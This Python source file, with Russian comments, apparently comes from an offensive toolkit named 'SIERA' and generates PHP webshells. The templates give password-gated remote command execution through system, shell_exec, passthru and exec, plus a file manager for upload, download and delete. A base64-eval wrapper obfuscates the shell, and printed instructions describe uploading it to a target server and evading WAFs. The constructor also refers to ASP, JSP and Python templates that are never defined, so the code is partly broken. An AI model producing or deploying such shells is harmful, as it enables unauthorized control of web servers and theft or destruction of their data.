# payloads/web/webshell_generator.py
import os
import base64
import random
import string
from colorama import Fore, Style

class WebshellGenerator:
    def __init__(self):
        self.webshell_templates = {
            'php_basic': self.php_basic_webshell,
            'php_advanced': self.php_advanced_webshell,
            'asp_webshell': self.asp_webshell,
            'jsp_webshell': self.jsp_webshell,
            'python_webshell': self.python_webshell
        }
    
    def php_basic_webshell(self, config):
        """Базовый PHP веб-шелл"""
        password = config.get('password', 'siera123')
        return f'''<?php
if(isset($_POST['{password}'])) {{
    $cmd = $_POST['{password}'];
    echo "<pre>";
    system($cmd);
    echo "</pre>";
}}
?>
<html>
<body>
<form method="post">
<input type="password" name="pass" placeholder="Password">
<input type="text" name="{password}" placeholder="Command">
<input type="submit" value="Execute">
</form>
</body>
</html>'''
    
    def php_advanced_webshell(self, config):
        """Продвинутый PHP веб-шелл"""
        password = config.get('password', 'siera123')
        return f'''<?php
class SIERAWebshell {{
    private $password = "{password}";
    private $users = ["admin", "root", "user"];
    
    public function checkAuth() {{
        return isset($_POST['pass']) && $_POST['pass'] === $this->password;
    }}
    
    public function executeCommand($cmd) {{
        if(function_exists('shell_exec')) {{
            return shell_exec($cmd);
        }} elseif(function_exists('system')) {{
            ob_start();
            system($cmd);
            return ob_get_clean();
        }} elseif(function_exists('passthru')) {{
            ob_start();
            passthru($cmd);
            return ob_get_clean();
        }} elseif(function_exists('exec')) {{
            exec($cmd, $output);
            return implode("\\n", $output);
        }} else {{
            return "No command execution functions available";
        }}
    }}
    
    public function fileManager() {{
        $action = $_POST['action'] ?? '';
        $file = $_POST['file'] ?? '';
        
        switch($action) {{
            case 'download':
                if(file_exists($file)) {{
                    header('Content-Type: application/octet-stream');
                    header('Content-Disposition: attachment; filename="'.basename($file).'"');
                    readfile($file);
                    exit;
                }}
                break;
            case 'upload':
                if(isset($_FILES['upload_file'])) {{
                    move_uploaded_file($_FILES['upload_file']['tmp_name'], $_FILES['upload_file']['name']);
                    return "File uploaded successfully";
                }}
                break;
            case 'delete':
                if(file_exists($file)) {{
                    unlink($file);
                    return "File deleted";
                }}
                break;
        }}
        return "";
    }}
    
    public function showInterface() {{
        echo '<html><head><title>SIERA WebShell</title></head><body>';
        echo '<h2>SIERA Advanced WebShell</h2>';
        
        // Форма выполнения команд
        echo '<form method="post">';
        echo '<input type="password" name="pass" placeholder="Password" value="'.(isset($_POST['pass'])?$_POST['pass']:'').'">';
        echo '<input type="text" name="cmd" placeholder="Command" style="width: 300px;">';
        echo '<input type="submit" value="Execute">';
        echo '</form>';
        
        // Менеджер файлов
        echo '<h3>File Manager</h3>';
        echo '<form method="post" enctype="multipart/form-data">';
        echo '<input type="hidden" name="pass" value="'.(isset($_POST['pass'])?$_POST['pass']:'').'">';
        echo '<input type="file" name="upload_file">';
        echo '<input type="submit" name="action" value="upload">';
        echo '</form>';
        
        // Список файлов
        echo '<h3>Current Directory: '.getcwd().'</h3>';
        $files = scandir('.');
        echo '<table border="1">';
        foreach($files as $file) {{
            if($file != '.' && $file != '..') {{
                echo '<tr>';
                echo '<td>'.$file.'</td>';
                echo '<td>'.(is_dir($file)?'DIR':'FILE').'</td>';
                echo '<td>'.filesize($file).' bytes</td>';
                echo '<td>';
                echo '<form method="post" style="display:inline;">';
                echo '<input type="hidden" name="pass" value="'.(isset($_POST['pass'])?$_POST['pass']:'').'">';
                echo '<input type="hidden" name="file" value="'.$file.'">';
                echo '<input type="submit" name="action" value="download">';
                echo '<input type="submit" name="action" value="delete">';
                echo '</form>';
                echo '</td>';
                echo '</tr>';
            }}
        }}
        echo '</table>';
        echo '</body></html>';
    }}
    
    public function run() {{
        if($this->checkAuth()) {{
            if(isset($_POST['cmd'])) {{
                $result = $this->executeCommand($_POST['cmd']);
                echo "<pre>".htmlspecialchars($result)."</pre>";
            }}
            $this->fileManager();
            $this->showInterface();
        }} else {{
            echo '<form method="post"><input type="password" name="pass" placeholder="Password"><input type="submit" value="Login"></form>';
        }}
    }}
}}

$webshell = new SIERAWebshell();
$webshell->run();
?>'''
    
    def generate_webshell(self, shell_type, config, filename=None):
        """Генерация веб-шелла"""
        if shell_type not in self.webshell_templates:
            print(f"{Fore.RED}[-] Неизвестный тип веб-шелла{Style.RESET_ALL}")
            return None
            
        template = self.webshell_templates[shell_type]
        code = template(config)
        
        if not filename:
            extension = self.get_file_extension(shell_type)
            filename = f"{shell_type}_webshell.{extension}"
        
        try:
            with open(filename, 'w') as f:
                f.write(code)
            
            print(f"{Fore.GREEN}[+] Веб-шелл создан: {filename}{Style.RESET_ALL}")
            self.print_webshell_instructions(shell_type, filename, config)
            
            return filename
        except Exception as e:
            print(f"{Fore.RED}[-] Ошибка создания веб-шелла: {e}{Style.RESET_ALL}")
            return None
    
    def get_file_extension(self, shell_type):
        """Получение расширения файла"""
        extensions = {
            'php_basic': 'php',
            'php_advanced': 'php',
            'asp_webshell': 'asp',
            'jsp_webshell': 'jsp',
            'python_webshell': 'py'
        }
        return extensions.get(shell_type, 'txt')
    
    def print_webshell_instructions(self, shell_type, filename, config):
        """Печать инструкций по использованию веб-шелла"""
        password = config.get('password', 'siera123')
        
        instructions = f'''
{Fore.YELLOW}[ИНСТРУКЦИИ ДЛЯ ВЕБ-ШЕЛЛА]{Style.RESET_ALL}

1. Загрузите файл {filename} на веб-сервер
2. Откройте в браузере: http://target.com/{filename}
3. Используйте пароль: {password}
4. Выполняйте команды операционной системы

{Fore.RED}[ПРЕДУПРЕЖДЕНИЕ]{Style.RESET_ALL}
- Современные WAF могут обнаружить веб-шелл
- Используйте обфускацию для скрытия кода
- Тестируйте только на своих серверах
        '''
        print(instructions)
    
    def obfuscate_php_code(self, code):
        """Обфускация PHP кода"""
        # Простая обфускация - кодирование в base64
        encoded = base64.b64encode(code.encode()).decode()
        obfuscated = f'''<?php
eval(base64_decode('{encoded}'));
?>'''
        return obfuscated
    
    def webshell_menu(self):
        """Меню генератора веб-шеллов"""
        while True:
            print(f'''
{Fore.MAGENTA}ГЕНЕРАТОР ВЕБ-ШЕЛЛОВ SIERA{Style.RESET_ALL}

{Fore.GREEN}[01]{Style.RESET_ALL} Базовый PHP шелл
{Fore.GREEN}[02]{Style.RESET_ALL} Продвинутый PHP шелл
{Fore.GREEN}[03]{Style.RESET_ALL} ASP шелл
{Fore.GREEN}[04]{Style.RESET_ALL} JSP шелл
{Fore.GREEN}[05]{Style.RESET_ALL} Python веб-шелл

{Fore.RED}[00]{Style.RESET_ALL} Назад
            ''')
            
            choice = input(f"{Fore.CYAN}Выберите тип веб-шелла:{Style.RESET_ALL} ")
            
            if choice == '01':
                self.create_basic_php_webshell()
            elif choice == '02':
                self.create_advanced_php_webshell()
            elif choice == '00':
                break
            else:
                print(f"{Fore.RED}Неверный выбор!{Style.RESET_ALL}")
    
    def create_basic_php_webshell(self):
        """Создание базового PHP веб-шелла"""
        config = {
            'password': input("Пароль (siera123): ") or "siera123"
        }
        
        filename = input("Имя файла (basic_shell.php): ") or "basic_shell.php"
        self.generate_webshell('php_basic', config, filename)
    
    def create_advanced_php_webshell(self):
        """Создание продвинутого PHP веб-шелла"""
        config = {
            'password': input("Пароль (siera123): ") or "siera123"
        }
        
        filename = input("Имя файла (advanced_shell.php): ") or "advanced_shell.php"
        
        # Опция обфускации
        obfuscate = input("Обфусцировать код? (y/n): ").lower() == 'y'
        
        shell_file = self.generate_webshell('php_advanced', config, filename)
        
        if obfuscate and shell_file:
            try:
                with open(shell_file, 'r') as f:
                    original_code = f.read()
                
                obfuscated_code = self.obfuscate_php_code(original_code)
                
                obfuscated_file = filename.replace('.php', '_obfuscated.php')
                with open(obfuscated_file, 'w') as f:
                    f.write(obfuscated_code)
                
                print(f"{Fore.GREEN}[+] Обфусцированная версия: {obfuscated_file}{Style.RESET_ALL}")
            except Exception as e:
                print(f"{Fore.RED}[-] Ошибка обфускации: {e}{Style.RESET_ALL}")
